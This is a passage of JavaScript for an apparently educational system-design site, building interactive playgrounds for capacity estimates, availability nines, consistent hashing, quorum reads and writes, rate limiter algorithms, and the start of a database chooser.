    if (sec >= 86400 * 2) return sdFmt(sec / 86400) + ' days';
    if (sec >= 3600) return sdFmt(sec / 3600) + ' hours';
    if (sec >= 60) return sdFmt(sec / 60) + ' minutes';
    if (sec >= 1) return sdFmt(sec) + ' seconds';
    return sdFmt(sec * 1000) + ' ms';
  }
  function sdHash(str) {
    var h = 0x811c9dc5;
    for (var i = 0; i < str.length; i++) { h ^= str.charCodeAt(i); h = Math.imul(h, 0x01000193); }
    h ^= h >>> 16; h = Math.imul(h, 0x85ebca6b); h ^= h >>> 13; h = Math.imul(h, 0xc2b2ae35); h ^= h >>> 16;
    return h >>> 0;
  }
  function sdField(name, label, value, extra) {
    return '<label class="play-mini">' + esc(label) + ' <input class="play-input num" data-f="' + name + '" inputmode="decimal" value="' + esc(value) + '"' + (extra || '') + '></label>';
  }

  /* capacity: back-of-the-envelope calculator */
  PLAY.capacity = function (box) {
    var F = [
      ['dau', 'Daily active users', '10000000'], ['reqs', 'Requests per user per day', '100'],
      ['ratio', 'Reads per write', '100'], ['size', 'Bytes per write', '2000'],
      ['peak', 'Peak / average', '3'], ['years', 'Keep data (years)', '5'],
      ['replicas', 'Copies of each byte', '3'], ['perserver', 'Requests/s per server', '2000']
    ];
    frame(box, 'Back-of-the-envelope calculator', '' +
      '<div class="sd-grid">' + F.map(function (f) { return sdField(f[0], f[1], opt(box, f[0], f[2])); }).join('') + '</div>' +
      '<table class="play-table sd-calc"><thead><tr><th>Quantity</th><th>Estimate</th><th>How</th></tr></thead><tbody data-o="rows"></tbody></table>' +
      '<p class="play-msg">Rounded to three significant figures in decimal units (1 KB = 1,000 bytes; a day is 86,400 seconds). Reads are assumed to return one record of the same size. The cache row uses the 80/20 rule (cache the hot 20 percent of a day\'s reads), an upper bound. Change one number at a time and watch which rows move.</p>');
    var inputs = $all('[data-f]', box);
    function v(n) { var el = $('[data-f=' + n + ']', box); return Math.max(0, sdN(el.value, 0)); }
    function run() {
      var dau = v('dau'), reqs = v('reqs'), ratio = v('ratio'), size = v('size'), peak = Math.max(1, v('peak')),
        years = v('years'), copies = Math.max(1, v('replicas')), per = Math.max(1, v('perserver'));
      var day = dau * reqs, avg = day / 86400, pk = avg * peak;
      var wShare = 1 / (ratio + 1), rShare = 1 - wShare;
      var wAvg = avg * wShare, rAvg = avg * rShare, wDay = day * wShare;
      var dataDay = wDay * size, dataAll = dataDay * 365 * years;
      var s100 = Math.ceil(pk / per), s60 = Math.ceil(pk / (per * 0.6)) + 2;
      var rows = [
        ['Requests per day', sdNum(day), 'users &times; requests per user'],
        ['Average requests per second', sdNum(avg) + '/s', 'per day &divide; 86,400'],
        ['Peak requests per second', sdNum(pk) + '/s', 'average &times; ' + sdFmt(peak)],
        ['Reads per second (average, peak)', sdNum(rAvg) + ' / ' + sdNum(rAvg * peak), sdFmt(ratio) + ' of every ' + sdFmt(ratio + 1) + ' requests'],
        ['Writes per second (average, peak)', sdNum(wAvg) + ' / ' + sdNum(wAvg * peak), '1 of every ' + sdFmt(ratio + 1) + ' requests'],
        ['New data per day', sdBytes(dataDay), 'writes per day &times; bytes per write'],
        ['Data kept after ' + sdFmt(years) + ' years', sdBytes(dataAll), 'per day &times; 365 &times; years'],
        ['Raw storage with copies', sdBytes(dataAll * copies), '&times; ' + sdFmt(copies) + ' copies'],
        ['Write bandwidth in', sdBytes(wAvg * size) + '/s', 'writes per second &times; size'],
        ['Read bandwidth out', sdBytes(rAvg * size) + '/s', 'reads per second &times; size'],
        ['Cache for the hot 20%', sdBytes(day * rShare * size * 0.2), '20% of a day\'s reads &times; size'],
        ['Servers at peak', s100 + ' flat out, ' + s60 + ' planned', 'peak &divide; per server; planned = at 60% busy, plus 2 spare']
      ];
      $('[data-o=rows]', box).innerHTML = rows.map(function (r) { return '<tr><td>' + r[0] + '</td><td>' + r[1] + '</td><td>' + r[2] + '</td></tr>'; }).join('');
    }
    inputs.forEach(function (el) { el.addEventListener('input', debounce(run, 120)); });
    run();
  };

  /* nines: availability to downtime, series and parallel */
  PLAY.nines = function (box) {
    frame(box, 'What do the nines really allow?', '' +
      '<div class="play-row wrap">' + sdField('a', 'Availability (%)', opt(box, 'value', '99.9')) +
        ['99', '99.9', '99.95', '99.99', '99.999'].map(function (p) { return '<button type="button" class="play-btn ghost sm" data-p="' + p + '">' + p + '%</button>'; }).join('') +
      '</div>' +
      '<table class="play-table"><thead><tr><th>Period</th><th>Allowed downtime</th></tr></thead><tbody data-o="down"></tbody></table>' +
      '<p class="play-label">Combine components</p>' +
      '<div class="sd-grid">' + sdField('x', 'Component A (%)', '99.9') + sdField('y', 'Component B (%)', '99.95') + sdField('z', 'Component C (%)', '99.99') + sdField('n', 'Copies of A', '2') + '</div>' +
      '<table class="play-table"><thead><tr><th>Arrangement</th><th>Availability</th><th>Down per year</th></tr></thead><tbody data-o="comb"></tbody></table>' +
      '<p class="play-msg">In series every part must be up, so availabilities multiply and the chain is weaker than its weakest link. In parallel the system is down only when every copy is down at once, which assumes copies fail independently: shared power, shared deploys or a shared database break that assumption.</p>');
    var f = function (n) { return $('[data-f=' + n + ']', box); };
    function pct(n) { return Math.min(100, Math.max(0, sdN(f(n).value, 0))) / 100; }
    function show(a) {
      var nines = a >= 1 ? Infinity : -Math.log10(1 - a);
      var p = a >= 1 ? '100' : (a * 100).toFixed(Math.min(10, Math.max(2, Math.ceil(nines) - 1))).replace(/0+$/, '').replace(/\.$/, '');
      return p + '% <span class="play-hint">(' + (isFinite(nines) ? sdFmt(nines) : 'infinite') + ' nines)</span>';
    }
    function run() {
      var a = pct('a'), down = 1 - a;
      $('[data-o=down]', box).innerHTML = [['Year (365.25 days)', 365.25 * 86400], ['Month (30 days)', 30 * 86400], ['Week', 7 * 86400], ['Day', 86400]]
        .map(function (r) { return '<tr><td>' + r[0] + '</td><td>' + sdDur(down * r[1]) + '</td></tr>'; }).join('');
      var x = pct('x'), y = pct('y'), z = pct('z'), n = Math.max(1, Math.min(10, Math.round(sdN(f('n').value, 2))));
      var yr = 365.25 * 86400;
      var rows = [
        ['A, B and C in series', x * y * z],
        ['A, B and C in parallel (any one is enough)', 1 - (1 - x) * (1 - y) * (1 - z)],
        [n + ' copies of A in parallel', 1 - Math.pow(1 - x, n)],
        [n + ' copies of A, then B, then C', (1 - Math.pow(1 - x, n)) * y * z]
      ];
      $('[data-o=comb]', box).innerHTML = rows.map(function (r) { return '<tr><td>' + r[0] + '</td><td>' + show(r[1]) + '</td><td>' + sdDur((1 - r[1]) * yr) + '</td></tr>'; }).join('');
    }
    $all('[data-f]', box).forEach(function (el) { el.addEventListener('input', debounce(run, 100)); });
    $all('[data-p]', box).forEach(function (b) { b.addEventListener('click', function () { f('a').value = b.getAttribute('data-p'); run(); }); });
    run();
  };

  /* hashring: consistent hashing vs hash mod N */
  PLAY.hashring = function (box) {
    var LETTERS = 'ABCDEFGHIJKLMNOP';
    frame(box, 'Consistent hashing ring', '' +
      '<div class="play-row wrap">' +
        sdField('nodes', 'Nodes', opt(box, 'nodes', '4'), ' min="1" max="12"') +
        sdField('vnodes', 'Virtual nodes each', opt(box, 'vnodes', '1'), ' min="1" max="256"') +
        sdField('keys', 'Keys', opt(box, 'keys', '1000'), ' min="50" max="20000"') +
        '<button type="button" class="play-btn" data-a="add">Add a node</button>' +
        '<button type="button" class="play-btn ghost" data-a="del">Remove a node</button>' +
      '</div>' +
      '<div class="sd-ring-wrap"><svg class="sd-ring" viewBox="0 0 300 300" role="img" aria-label="Hash ring with nodes and keys" data-o="ring"></svg>' +
      '<div class="sd-bars" data-o="bars"></div></div>' +
      '<p class="play-result" data-o="res"></p>' +
      '<p class="play-msg">Each node is hashed onto the ring once per virtual node; each key belongs to the first node point clockwise from its own hash. Press <em>Add a node</em> and compare how many keys move with how many <code>hash(key) mod N</code> would move. Then raise the virtual nodes and watch the load even out.</p>');
    var f = function (n) { return $('[data-f=' + n + ']', box); };
    var nodes = [], keyH = [], ring = [], owners = [], modOwners = [], vn = 1;
    function color(name) { return 'hsl(' + Math.round((LETTERS.indexOf(name) * 137.5) % 360) + ',62%,42%)'; }
    function buildRing() {
      ring = [];
      nodes.forEach(function (n) { for (var i = 0; i < vn; i++) ring.push({ pos: sdHash(n + '#' + i), node: n }); });
      ring.sort(function (a, b) { return a.pos - b.pos; });
    }
    function ownerOf(h) {
      var lo = 0, hi = ring.length - 1;
      if (h > ring[hi].pos) return ring[0].node;
      while (lo < hi) { var mid = (lo + hi) >> 1; if (ring[mid].pos >= h) hi = mid; else lo = mid + 1; }
      return ring[lo].node;
    }
    function assign() {
      buildRing();
      owners = keyH.map(ownerOf);
      modOwners = keyH.map(function (h) { return nodes[h % nodes.length]; });
    }
    function draw(moved) {
      var svg = '<circle class="k-line" cx="150" cy="150" r="112" fill="none"/>';
      var step = Math.max(1, Math.floor(keyH.length / 400));
      for (var i = 0; i < keyH.length; i += step) {
        var a = keyH[i] / 4294967296 * 2 * Math.PI - Math.PI / 2, isMoved = moved && moved[i];
        var r = isMoved ? 128 : 96;
        svg += '<circle cx="' + (150 + Math.cos(a) * r).toFixed(1) + '" cy="' + (150 + Math.sin(a) * r).toFixed(1) + '" r="' + (isMoved ? 2.6 : 1.7) + '" style="fill:' + color(owners[i]) + '"' + (isMoved ? ' class="sd-moved"' : ' opacity="0.75"') + '/>';
      }
      var big = vn <= 4;
      ring.forEach(function (p) {
        var a = p.pos / 4294967296 * 2 * Math.PI - Math.PI / 2;
        var x = 150 + Math.cos(a) * 112, y = 150 + Math.sin(a) * 112;
        svg += '<circle cx="' + x.toFixed(1) + '" cy="' + y.toFixed(1) + '" r="' + (big ? 9 : 3.4) + '" style="fill:' + color(p.node) + '" class="sd-node"/>';
        if (big) svg += '<text class="k-t-sm k-t-b k-t-c sd-node-l" x="' + x.toFixed(1) + '" y="' + (y + 4).toFixed(1) + '">' + p.node + '</text>';
      });
      svg += '<text class="k-t-sm k-t-c" x="150" y="146">' + nodes.length + ' nodes, ' + ring.length + ' points</text>';
      svg += '<text class="k-t-sm k-t-c" x="150" y="162">' + keyH.length + ' keys</text>';
      $('[data-o=ring]', box).innerHTML = svg;
      var counts = {}; nodes.forEach(function (n) { counts[n] = 0; });
      owners.forEach(function (o) { counts[o]++; });
      var max = Math.max.apply(null, nodes.map(function (n) { return counts[n]; })), mean = keyH.length / nodes.length;
      $('[data-o=bars]', box).innerHTML = nodes.map(function (n) {
        return '<div class="sd-bar"><span class="sd-bar-l"><i style="background:' + color(n) + '"></i>' + n + '</span>' +
          '<span class="sd-bar-t"><b style="width:' + (counts[n] / Math.max(1, max) * 100).toFixed(1) + '%;background:' + color(n) + '"></b></span><span class="sd-bar-n">' + counts[n] + '</span></div>';
      }).join('') + '<p class="play-hint">Busiest node holds ' + sdFmt(max / mean) + '&times; the average share.</p>';
    }
    function reset() {
      var n = Math.max(1, Math.min(12, Math.round(sdN(f('nodes').value, 4))));
      vn = Math.max(1, Math.min(256, Math.round(sdN(f('vnodes').value, 1))));
      var k = Math.max(50, Math.min(20000, Math.round(sdN(f('keys').value, 1000))));
      nodes = LETTERS.slice(0, n).split('');
      keyH = []; for (var i = 0; i < k; i++) keyH.push(sdHash('key-' + i));
      assign(); draw(null);
      var res = $('[data-o=res]', box); res.className = 'play-result'; res.textContent = '';
    }
    function change(add) {
      var before = owners.slice(), beforeMod = modOwners.slice(), name;
      if (add) {
        if (nodes.length >= 12) return;
        name = LETTERS.split('').filter(function (l) { return nodes.indexOf(l) === -1; })[0];
        nodes.push(name);
      } else {
        if (nodes.length <= 1) return;
        name = nodes.pop();
      }
      f('nodes').value = nodes.length;
      assign();
      var moved = owners.map(function (o, i) { return o !== before[i]; });
      var m = moved.filter(Boolean).length, mm = modOwners.filter(function (o, i) { return o !== beforeMod[i]; }).length;
      var ideal = add ? 1 / nodes.length : 1 / (nodes.length + 1), K = keyH.length;
      draw(moved);
      var res = $('[data-o=res]', box);
      res.className = 'play-result ok';
      res.innerHTML = (add ? 'Added node <strong>' + name + '</strong>. ' : 'Removed node <strong>' + name + '</strong>. ') +
        'Consistent hashing moved <strong>' + m + '</strong> of ' + K + ' keys (' + sdFmt(m / K * 100) + '%; the ideal is ' + sdFmt(ideal * 100) + '%). ' +
        '<code>hash mod N</code> would have moved <strong>' + mm + '</strong> (' + sdFmt(mm / K * 100) + '%). Moved keys are drawn outside the ring.';
    }
    ['nodes', 'vnodes', 'keys'].forEach(function (n) { f(n).addEventListener('input', debounce(reset, 250)); });
    $('[data-a=add]', box).addEventListener('click', function () { change(true); });
    $('[data-a=del]', box).addEventListener('click', function () { change(false); });
    reset();
  };

  /* quorum: N, W and R in a leaderless store */
  PLAY.quorum = function (box) {
    frame(box, 'Quorum reads and writes', '' +
      '<div class="play-row wrap">' +
        sdField('n', 'Replicas N', opt(box, 'n', '3'), ' min="1" max="9"') +
        sdField('w', 'Write quorum W', opt(box, 'w', '2'), ' min="1" max="9"') +
        sdField('r', 'Read quorum R', opt(box, 'r', '2'), ' min="1" max="9"') +
      '</div>' +
      '<div class="play-row wrap">' +
        '<button type="button" class="play-btn ghost sm" data-p="3,2,2">Balanced 3/2/2</button>' +
        '<button type="button" class="play-btn ghost sm" data-p="3,3,1">Fast reads 3/3/1</button>' +
        '<button type="button" class="play-btn ghost sm" data-p="3,1,3">Fast writes 3/1/3</button>' +
        '<button type="button" class="play-btn ghost sm" data-p="3,1,1">Eventual 3/1/1</button>' +
        '<button type="button" class="play-btn ghost sm" data-p="5,3,3">Five replicas 5/3/3</button>' +
      '</div>' +
      '<svg class="sd-quorum" viewBox="0 0 640 132" role="img" aria-label="Replicas reached by a write and by a read" data-o="pic"></svg>' +
      '<ul class="sd-facts" data-o="facts"></ul>' +
      '<p class="play-msg">The picture shows the worst case: the read happens to ask the replicas the write reached last. If R + W &gt; N they still share at least one replica, so the read finds the newest version. Real stores add details (sloppy quorums, read repair, failed writes left on some replicas) that weaken this guarantee.</p>');
    var f = function (n) { return $('[data-f=' + n + ']', box); };
    function run() {
      var N = Math.max(1, Math.min(9, Math.round(sdN(f('n').value, 3))));
      var W = Math.max(1, Math.min(N, Math.round(sdN(f('w').value, 2))));
      var R = Math.max(1, Math.min(N, Math.round(sdN(f('r').value, 2))));
      var gap = 640 / N, bw = Math.min(58, gap - 12), svg = '';
      svg += '<text class="k-t-sm k-t-b k-t-helm" x="4" y="14">write reaches W = ' + W + '</text>';
      svg += '<text class="k-t-sm k-t-b k-t-e" x="636" y="14">read asks R = ' + R + '</text>';
      for (var i = 0; i < N; i++) {
        var inW = i < W, inR = i >= N - R, cx = gap * i + gap / 2, x = cx - bw / 2;
        var cls = inW && inR ? 'k-pod' : inW ? 'k-pod-new' : inR ? 'k-svc' : 'k-box';
        svg += '<rect class="' + cls + '" x="' + x.toFixed(1) + '" y="40" width="' + bw.toFixed(1) + '" height="46" rx="6"/>';
        svg += '<text class="k-t k-t-b k-t-c" x="' + cx.toFixed(1) + '" y="60">' + (i + 1) + '</text>';
        svg += '<text class="k-t-sm k-t-c" x="' + cx.toFixed(1) + '" y="77">' + (inW ? 'v2' : 'v1') + '</text>';
        if (inW) svg += '<path class="k-line-helm" d="M' + (x + 4).toFixed(1) + ' 30 H' + (x + bw - 4).toFixed(1) + '"/>';
        if (inR) svg += '<path class="k-line" d="M' + (x + 4).toFixed(1) + ' 96 H' + (x + bw - 4).toFixed(1) + '"/>';
        if (inW && inR) svg += '<text class="k-t-sm k-t-b k-t-ok k-t-c" x="' + cx.toFixed(1) + '" y="116">overlap</text>';
      }
      $('[data-o=pic]', box).innerHTML = svg;
      var ov = R + W - N, facts = [];
      facts.push(ov > 0 ?
        '<li class="ok"><strong>R + W = ' + (R + W) + ' &gt; N = ' + N + '.</strong> Any ' + R + ' replicas include at least ' + ov + ' that took the latest write, so reads see it.</li>' :
        '<li class="bad"><strong>R + W = ' + (R + W) + ' &le; N = ' + N + '.</strong> A read can miss every replica the write reached and return stale data: eventual consistency.</li>');
      facts.push('<li>Writes keep working with up to <strong>' + (N - W) + '</strong> replica' + (N - W === 1 ? '' : 's') + ' down; reads with up to <strong>' + (N - R) + '</strong>.</li>');
      facts.push(W * 2 > N ?
        '<li class="ok">W &gt; N/2, so two writes to the same key always meet at a replica that can order them.</li>' :
        '<li class="bad">W &le; N/2, so two concurrent writes can land on disjoint replicas; you need conflict resolution (last-write-wins, vector clocks, CRDTs).</li>');
      facts.push('<li>Latency: a write waits for the ' + W + (W === 1 ? 'st' : W === 2 ? 'nd' : W === 3 ? 'rd' : 'th') + ' fastest replica, a read for the ' + R + (R === 1 ? 'st' : R === 2 ? 'nd' : R === 3 ? 'rd' : 'th') + ' fastest. Smaller quorums are faster and less consistent.</li>');
      $('[data-o=facts]', box).innerHTML = facts.join('');
    }
    $all('[data-f]', box).forEach(function (el) { el.addEventListener('input', debounce(run, 100)); });
    $all('[data-p]', box).forEach(function (b) {
      b.addEventListener('click', function () { var p = b.getAttribute('data-p').split(','); f('n').value = p[0]; f('w').value = p[1]; f('r').value = p[2]; run(); });
    });
    run();
  };

  /* ratelimit: five limiter algorithms on live traffic */
  PLAY.ratelimit = function (box) {
    var ALGOS = {
      token: ['Token bucket', function (c, r) { return 'A bucket holds up to ' + c + ' tokens and refills at ' + r + ' per second. Each request takes a token; with none left it is rejected. A burst of ' + c + ' passes at once, then ' + r + ' per second.'; }],
      leaky: ['Leaky bucket (queue)', function (c, r) { return 'Requests join a queue of ' + c + ' that drains at exactly ' + r + ' per second, so the output is perfectly smooth. Bursts wait in the queue (yellow) and overflow is rejected.'; }],
      fixed: ['Fixed window counter', function (c, r, w) { return 'Counts requests in fixed ' + w + '-second windows and allows ' + c + ' per window. One counter per client, but up to ' + (2 * c) + ' can pass around a window boundary.'; }],
      sliding: ['Sliding window log', function (c, r, w) { return 'Keeps a timestamp for every accepted request and allows ' + c + ' in any ' + w + '-second span. Exact, but stores one entry per request.'; }],
      counter: ['Sliding window counter', function (c, r, w) { return 'Estimates a sliding ' + w + '-second window from two counters: the previous window, weighted by how much of it still overlaps, plus the current one. Close to exact and cheap.'; }]
    };
    frame(box, 'Rate limiter simulator', '' +
      '<div class="play-row wrap">' +
        '<label class="play-mini">Algorithm <select class="play-select" data-f="algo">' + Object.keys(ALGOS).map(function (k) { return '<option value="' + k + '">' + ALGOS[k][0] + '</option>'; }).join('') + '</select></label>' +
        sdField('cap', 'Capacity C (burst)', opt(box, 'capacity', '10'), ' min="1" max="50"') +
        sdField('rate', 'Rate R (per second)', opt(box, 'rate', '5'), ' min="0.5" max="50"') +
      '</div>' +
      '<p class="play-hint" data-o="about"></p>' +
      '<div class="play-row wrap">' +
        '<button type="button" class="play-btn" data-a="one">Send 1</button>' +
        '<button type="button" class="play-btn" data-a="burst">Burst of C</button>' +
        '<button type="button" class="play-btn ghost" data-a="steady">Steady 2&times;R: off</button>' +
        '<button type="button" class="play-btn ghost" data-a="edge">Burst at a window edge</button>' +
        '<button type="button" class="play-btn ghost" data-a="reset">Reset</button>' +
      '</div>' +
      '<svg class="sd-timeline" viewBox="0 0 720 150" role="img" aria-label="Requests over the last ten seconds" data-o="tl"></svg>' +
      '<div class="play-meter"><span data-o="bar"></span></div>' +
      '<p class="play-result" data-o="state"></p>' +
      '<p class="play-msg">Green requests were allowed, red ones got <code>429 Too Many Requests</code>, yellow ones were queued and delayed. Try <em>Burst at a window edge</em> with each algorithm and compare the most requests let through within half a second.</p>');
    var f = function (n) { return $('[data-f=' + n + ']', box); };
    var algo, C, R, Wn, st, events, steadyTimer = null, timers = [], seq = 0;
    algo = opt(box, 'algo', 'token'); if (!ALGOS[algo]) algo = 'token'; f('algo').value = algo;
    function now() { return performance.now() / 1000; }
    function reset() {
      algo = f('algo').value; C = Math.max(1, Math.min(50, Math.round(sdN(f('cap').value, 10)))); R = Math.max(0.5, Math.min(50, sdN(f('rate').value, 5)));
      Wn = C / R; var t = now();
      st = { tokens: C, last: t, q: 0, win: Math.floor(t / Wn), count: 0, prev: 0, log: [] };
      events = []; seq = 0;
      $('[data-o=about]', box).textContent = ALGOS[algo][1](C, sdFmt(R), sdFmt(Wn));
      render();
    }
    function decide(t) {
      if (algo === 'token') {
        st.tokens = Math.min(C, st.tokens + (t - st.last) * R); st.last = t;
        if (st.tokens >= 1) { st.tokens -= 1; return 'ok'; } return 'bad';
      }
      if (algo === 'leaky') {
        st.q = Math.max(0, st.q - (t - st.last) * R); st.last = t;
        if (st.q + 1 <= C + 1e-9) { st.q += 1; return st.q > 1.05 ? 'wait' : 'ok'; } return 'bad';
      }
      var w = Math.floor(t / Wn);
      if (algo === 'fixed') {
        if (w !== st.win) { st.win = w; st.count = 0; }
        if (st.count < C) { st.count++; return 'ok'; } return 'bad';
      }
      if (algo === 'sliding') {
        st.log = st.log.filter(function (x) { return x > t - Wn; });
        if (st.log.length < C) { st.log.push(t); return 'ok'; } return 'bad';
      }
      if (w !== st.win) { st.prev = w === st.win + 1 ? st.count : 0; st.win = w; st.count = 0; }
      var weight = 1 - (t / Wn - w);
      if (st.prev * weight + st.count + 1 <= C + 1e-9) { st.count++; return 'ok'; } return 'bad';
    }
    function send() { var t = now(); events.push({ t: t, r: decide(t), k: seq++ }); if (events.length > 600) events.shift(); render(); }
    function burst(n, gapMs, delayMs) {
      for (var i = 0; i < n; i++) timers.push(setTimeout(send, (delayMs || 0) + i * gapMs));
    }
    function clearTimers() { timers.forEach(clearTimeout); timers = []; }
    function maxInSpan(span) {
      var ok = events.filter(function (e) { return e.r !== 'bad'; }).map(function (e) { return e.t; }), best = 0, j = 0;
      for (var i = 0; i < ok.length; i++) { while (ok[i] - ok[j] >= span) j++; best = Math.max(best, i - j + 1); }
      return best;
    }
    function render() {
      if (!box.isConnected) return;
      var t = now(), x0 = 24, x1 = 700, span = 10, svg = '';
      function X(tt) { return x0 + (tt - (t - span)) / span * (x1 - x0); }
      svg += '<path class="k-line" d="M' + x0 + ' 120 H' + x1 + '"/>';
      for (var s = 0; s <= span; s += 2) svg += '<text class="k-t-sm k-t-c" x="' + X(t - span + s).toFixed(1) + '" y="140">' + (s === span ? 'now' : '-' + (span - s) + ' s') + '</text>';
      if (algo === 'fixed' || algo === 'counter') {
        for (var b = Math.ceil((t - span) / Wn) * Wn; b <= t; b += Wn) svg += '<path class="k-line k-dash" d="M' + X(b).toFixed(1) + ' 22 V120"/>';
        svg += '<text class="k-t-sm" x="' + x0 + '" y="14">dashed lines: window boundaries every ' + sdFmt(Wn) + ' s</text>';
      }
      if (algo === 'sliding') {
        svg += '<rect class="s-trust" x="' + X(t - Wn).toFixed(1) + '" y="22" width="' + (X(t) - X(t - Wn)).toFixed(1) + '" height="98" opacity="0.35"/>';
        svg += '<text class="k-t-sm" x="' + x0 + '" y="14">shaded: the sliding window of the last ' + sdFmt(Wn) + ' s</text>';
      }
      events.forEach(function (e) {
        if (e.t < t - span) return;
        var cls = e.r === 'ok' ? 's-good' : e.r === 'wait' ? 's-warn' : 's-bad';
        svg += '<circle class="' + cls + '" cx="' + X(e.t).toFixed(1) + '" cy="' + (34 + (e.k % 7) * 12) + '" r="4.5"/>';
      });
      $('[data-o=tl]', box).innerHTML = svg;
      var level, label, bar = $('[data-o=bar]', box), w = Math.floor(t / Wn);
      if (algo === 'token') { level = Math.min(C, st.tokens + (t - st.last) * R); label = 'Tokens left: <strong>' + sdFmt(level) + '</strong> of ' + C + ', refilling at ' + sdFmt(R) + '/s.'; level = level / C; }
      else if (algo === 'leaky') { level = Math.max(0, st.q - (t - st.last) * R); label = 'Queue: <strong>' + sdFmt(level) + '</strong> of ' + C + ', draining at ' + sdFmt(R) + '/s; a new request would wait ' + sdFmt(level / R) + ' s.'; level = level / C; }
      else if (algo === 'fixed') { var c = w === st.win ? st.count : 0; label = 'This window: <strong>' + c + '</strong> of ' + C + '; it resets in ' + sdFmt((w + 1) * Wn - t) + ' s.'; level = 1 - c / C; }
      else if (algo === 'sliding') { var n = st.log.filter(function (x) { return x > t - Wn; }).length; label = 'In the last ' + sdFmt(Wn) + ' s: <strong>' + n + '</strong> of ' + C + ' (' + st.log.length + ' timestamps stored).'; level = 1 - n / C; }
      else {
        var cur = w === st.win ? st.count : 0, prev = w === st.win ? st.prev : (w === st.win + 1 ? st.count : 0), wt = 1 - (t / Wn - w), est = prev * wt + cur;
        label = 'Estimate: ' + prev + ' &times; ' + sdFmt(wt) + ' + ' + cur + ' = <strong>' + sdFmt(est) + '</strong> of ' + C + '.'; level = 1 - est / C;
      }
      level = Math.max(0, Math.min(1, level));
      bar.style.width = (level * 100).toFixed(1) + '%';
      bar.className = level > 0.5 ? 'ok' : level > 0.15 ? 'mid' : 'bad';
      var okN = events.filter(function (e) { return e.r === 'ok'; }).length, badN = events.filter(function (e) { return e.r === 'bad'; }).length, waitN = events.length - okN - badN;
      var peak = maxInSpan(0.5), over = peak > C + R * 0.5 + 0.5, stEl = $('[data-o=state]', box);
      stEl.className = 'play-result' + (over ? ' bad' : '');
      stEl.innerHTML = label + '<br>Allowed ' + okN + ', queued ' + waitN + ', rejected ' + badN + '. Most let through within any half second: <strong>' + peak + '</strong>' +
        (over ? ', far above the intended burst of ' + C : '') + '.';
    }
    function setSteady(on) {
      var btn = $('[data-a=steady]', box);
      if (steadyTimer) { clearInterval(steadyTimer); steadyTimer = null; }
      if (on) steadyTimer = setInterval(send, 1000 / (2 * R));
      btn.innerHTML = 'Steady 2&times;R: ' + (on ? 'on' : 'off');
    }
    $('[data-a=one]', box).addEventListener('click', send);
    $('[data-a=burst]', box).addEventListener('click', function () { burst(C, 15, 0); });
    $('[data-a=steady]', box).addEventListener('click', function () { setSteady(!steadyTimer); });
    $('[data-a=edge]', box).addEventListener('click', function () {
      var t = now(), b = Math.ceil(t / Wn) * Wn;
      if (b - t < 0.4) b += Wn;
      var start = (b - t - 0.2) * 1000;
      burst(C, 12, start);
      burst(C, 12, start + 260);
    });
    $('[data-a=reset]', box).addEventListener('click', function () { clearTimers(); setSteady(false); reset(); });
    ['algo', 'cap', 'rate'].forEach(function (n) { f(n).addEventListener(n === 'algo' ? 'change' : 'input', debounce(function () { clearTimers(); setSteady(false); reset(); }, 200)); });
    reset();
    var tick = setInterval(function () {
      if (!box.isConnected) { clearInterval(tick); return; }
      var r = box.getBoundingClientRect();
      if (r.bottom > 0 && r.top < (window.innerHeight || 800)) render();
    }, 120);
  };

  /* ======================================================================
     Databases playgrounds: dbpick (chooser) and vectors (similarity search)
     ====================================================================== */
  function dbRoot() { var r = document.body.getAttribute('data-root') || '.'; return r.replace(/\/$/, ''); }

  /* dbpick: rank database families for a described workload */
  PLAY.dbpick = function (box) {
    var Q = {
      shape: ['Your data looks like', [
        ['rel', 'Related records (orders, users)'], ['doc', 'Documents with varied fields'],
        ['kv', 'Values looked up by key'], ['wide', 'Huge event streams per key'],
        ['graph', 'Connected data (who knows whom)'], ['ts', 'Timestamped metrics or readings'],
        ['text', 'Text searched by keywords'], ['vec', 'Embeddings for AI search']]],
      load: ['Main workload', [
        ['oltp', 'Many small transactions'], ['read', 'Read-heavy, low latency'],
        ['write', 'Write-heavy ingest'], ['olap', 'Analytics: scans, aggregates'],
        ['search', 'Search, ranking, retrieval'], ['realtime', 'Live updates, offline sync']]],
      cons: ['Correctness', [
        ['strict', 'Exact: money, stock, bookings'], ['normal', 'Normal transactional app'],
        ['relaxed', 'Eventual is fine (feeds, caches)']]],
      scale: ['Scale', [
        ['small', 'Fits one machine (about 1 TB)'], ['large', 'Many TB or 100k+ ops/s'],
        ['global', 'Writes on several continents']]],
      host: ['Where it runs', [
        ['any', 'No preference'], ['aws', 'AWS'], ['gcp', 'Google Cloud'], ['azure', 'Microsoft Azure'],
        ['oss', 'Self-hosted open source'], ['baas', 'All-in-one platform (BaaS)'],
        ['edge', 'Serverless and edge'], ['embedded', 'Inside the app or device']]]
    };
    var PRESETS = {
      api: ['REST or GraphQL API', 'rel oltp normal small any', 'An API backend for a shop: users, orders and payments, mostly small transactions.'],
      rag: ['AI chatbot (RAG)', 'vec search normal small any', 'A chatbot that answers from your documents: embed the text, retrieve the closest chunks, send them to a language model.'],
      leaderboard: ['Game leaderboard', 'kv read relaxed large any', 'Millions of players whose scores change constantly, and everyone wants their rank right now.'],
      iot: ['IoT sensors', 'ts write relaxed large any', 'Warehouse robots report temperature, battery and position every second.'],
      catalog: ['Product catalog', 'doc read normal small any', 'Two million products whose attributes differ by category, read far more often than written.'],
      mobile: ['Offline mobile app', 'doc realtime normal small baas', 'Field staff use the app with poor signal; their changes must sync when they are back online.'],
      analytics: ['Analytics dashboards', 'rel olap relaxed large any', 'Revenue and funnels over billions of events, refreshed every few seconds.'],
      saas: ['Multi-tenant SaaS', 'rel oltp normal large any', 'Thousands of customer companies share one product, and a few tenants are huge.'],
      ledger: ['Payments ledger', 'rel oltp strict large any', 'Balances must never be wrong, even at tens of thousands of transfers per second, with a full audit trail.'],
      social: ['Social graph', 'graph read relaxed large any', 'Followers, friends of friends and "people you may know".']
    };
    /* s: data shape fit, l: workload fit, c: correctness, z: scale (0 to 10). p: products per host. a: host bonus overrides. */
    var C = [
      { id: 'pg', fam: 'Relational', m: '02-relational-databases', sor: 1,
        p: { any: 'PostgreSQL (managed or self-hosted)', aws: 'Amazon RDS or Aurora PostgreSQL', gcp: 'Cloud SQL or AlloyDB for PostgreSQL', azure: 'Azure Database for PostgreSQL', oss: 'PostgreSQL with CloudNativePG or Patroni', baas: 'Supabase (PostgreSQL underneath)', edge: 'Neon or Prisma Postgres over HTTP' },
        s: { rel: 10, doc: 7, kv: 5, wide: 3, graph: 4, ts: 5, text: 5, vec: 6 }, l: { oltp: 10, read: 7, write: 6, olap: 4, search: 5, realtime: 4 },
